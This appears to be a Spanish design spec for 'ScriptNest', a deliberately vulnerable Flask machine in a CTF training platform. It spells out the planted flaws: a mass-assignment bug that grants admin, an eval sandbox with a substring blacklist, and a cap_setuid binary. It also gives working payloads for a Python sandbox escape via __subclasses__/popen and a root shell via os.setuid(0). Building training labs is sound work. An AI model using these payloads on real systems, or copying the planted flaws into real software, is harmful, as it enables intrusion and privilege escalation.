# Máquina Vulnerable 3 — ScriptNest

> Reemplaza a la antigua "ShadowAdmin". Cambia el privesc de `sudo`+GTFOBins
> (inviable bajo gVisor: el bit **setuid** no se honra, H-12) a **Linux
> capabilities** (`cap_setuid+ep`), que gVisor **sí** honra (verificado, H-26).
> Conserva el valor pedagógico de consultar **GTFOBins** (sección *Capabilities*).

## 1. Descripción general

ScriptNest es la tercera máquina del motor de laboratorios de DominioHackCTF,
dificultad **Medium–Hard**. Tercer stack distinto: **Python 3 + Flask** (máquina 1
= PHP/Apache/MariaDB; máquina 2 = Node/Express/EJS). Simula un portal interno con
registro/login, un fallo de **control de acceso** que permite auto-promoverse a
administrador, un **ejecutor de scripts Python** en el panel admin vulnerable a
**sandbox escape (RCE)**, y una **escalada de privilegios por capability** mal
asignada a un binario.

Imagen Docker autocontenida, modelo "llegar y levantar", bajo gVisor (`runsc`).

## 2. Objetivos de aprendizaje

| Categoría | Concepto |
|---|---|
| Broken Access Control | Mass-assignment / parameter tampering: el backend aplica campos no previstos del formulario → `is_admin = 0 → 1` |
| RCE en Python | Escape de un "sandbox" de `eval` (no `os`/`subprocess` directos) vía la jerarquía de clases (`().__class__.__bases__[0].__subclasses__()`) |
| Escalada de privilegios | Enumeración de capabilities (`getcap -r /`) y abuso de `cap_setuid+ep` sobre un binario, según GTFOBins |

## 3. Stack técnico

- **Web:** Python 3 + Flask (servidor de desarrollo), sesiones con cookie firmada.
- **Datos:** SQLite (archivo efímero en el contenedor; sin persistencia entre reinicios).
- **Base:** `python:3.12-slim` (Debian). Servicio corre como usuario sin privilegios `web`.
- **Aislamiento:** contenedor bajo gVisor (`runsc`), sin puertos publicados (se llega por VPN).

## 4. Cadena de explotación

### 4.1 Acceso y escalada a administrador (Broken Access Control)
- `POST /register` crea un usuario normal (`is_admin = 0`).
- `POST /profile` actualiza el perfil **aplicando a ciegas los campos enviados** a la
  fila del usuario. El formulario solo muestra `display_name`/`email`, pero el backend
  no filtra: enviar `is_admin=1` (por curl/DevTools/Burp) promueve al usuario a admin.
- Resultado: acceso al panel `/admin`.

### 4.2 RCE — Python sandbox escape
- `/admin` expone un "ejecutor de scripts": evalúa una expresión Python con
  `eval(code, {'__builtins__': {}})` y una **lista negra de subcadenas**:
  `import`, `subprocess`, `eval`, `exec`, `compile`, `system`, `os.`,
  `__builtins__`, `getattr`, `setattr`, `__mro__`, `lambda`, `breakpoint`.
  Bloquea las vías directas y las variantes más comunes (incluida `['system']`
  y la ofuscación con `getattr`/`__mro__`); **no** bloquea
  `popen`/`__globals__`/`__bases__`/`__subclasses__` (el camino previsto).
- No se puede usar `os`/`subprocess`/`system` directo, pero se escapa con la técnica clásica:
  `[x.__init__.__globals__['popen']('id').read() for x in ().__class__.__bases__[0].__subclasses__() if x.__name__=='_wrap_close']`
  → ejecuta comandos como el usuario `web` y devuelve la salida en la página.
- Resultado: ejecución de comandos de bajo privilegio. **`user.txt`** legible aquí.

### 4.3 Privesc — capability mal asignada
- Enumeración: `getcap -r / 2>/dev/null` revela un binario de "mantenimiento" con
  `cap_setuid+ep` (p. ej. una copia de Python en `/usr/local/bin/`).
- Explotación (GTFOBins → *Capabilities*): el binario hace `os.setuid(0)` y lanza una
  shell/lee el archivo → **root**.
- Resultado: **`root.txt`**.

## 5. Flags

| Flag | Dónde | Cómo |
|---|---|---|
| `user.txt` | home de `web` | tras el RCE (sandbox escape) |
| `root.txt` | `/root` (600) | tras el privesc por capability |

## 6. Decisiones de implementación (cerradas)
- Nombre/slug: **ScriptNest** / `scriptnest`, imagen `scriptnest:latest`, puerto interno 5000.
- Privesc por **capability** (no sudo): justificado por H-12 (setuid) + H-26 (caps sí funcionan).
- El Flask corre como `web` **sin** capabilities; la cap vive en un binario separado.
- Credenciales: no hay admin por defecto; el usuario se auto-promueve (el fallo es el punto).

## 7. Estado de construcción
- [x] Spec (este archivo)
- [x] Base: app Flask (auth + mass-assignment + panel admin + ejecutor), Dockerfile, compose, entrypoint
- [x] Filtro del sandbox + payload documentado (escape por `__subclasses__` → `popen`)
- [x] Binario con `cap_setuid` (`/usr/local/bin/sn-maint`) + flags + privesc
- [x] **Prueba e2e completa bajo gVisor (04-dic): cadena 4/4 verificada por curl**
      - mass-assignment `is_admin=1` → `/admin` 200
      - RCE sandbox escape → `uid=1000(web)`
      - `getcap -r /` → `/usr/local/bin/sn-maint cap_setuid=ep`
      - privesc → `root.txt`; user.txt legible por `web`
- [x] README (`README.md`) + writeups ES/EN (`docs/writeups/ScriptNest/`) + ficha (`contenido/maquinas/scriptnest.md`)
- [x] Filtro del sandbox endurecido (06-dic): bloquea `system`/`os.`/`getattr`/`__mro__`/`lambda`/… sin romper el payload previsto (verificado por rebuild + curl)
- [x] registrado en dev (06-dic): imagen `scriptnest:latest` construida + alta en la BD dev (máquina + flags hasheadas) + verificado. **No** va en el seed (catálogo no pre-asignado; se agrega por el panel, como FileLeak). Alta en **prod** pendiente por el panel admin

## 8. Payloads de referencia (para el writeup)
- **A admin:** en `POST /profile`, agregar el campo `is_admin=1` (curl/DevTools/Burp).
- **RCE (ejecutor `/admin`):**
  `[x.__init__.__globals__['popen']('id').read() for x in ().__class__.__bases__[0].__subclasses__() if x.__name__=='_wrap_close']`
- **Enumeración:** vía el RCE, `getcap -r / 2>/dev/null` → `/usr/local/bin/sn-maint cap_setuid=ep`.
- **Privesc (GTFOBins capabilities, python):**
  `sn-maint -c 'import os; os.setuid(0); os.system("/bin/bash")'` (shell root) o
  `sn-maint -c 'import os; os.setuid(0); print(open("/root/root.txt").read())'`.
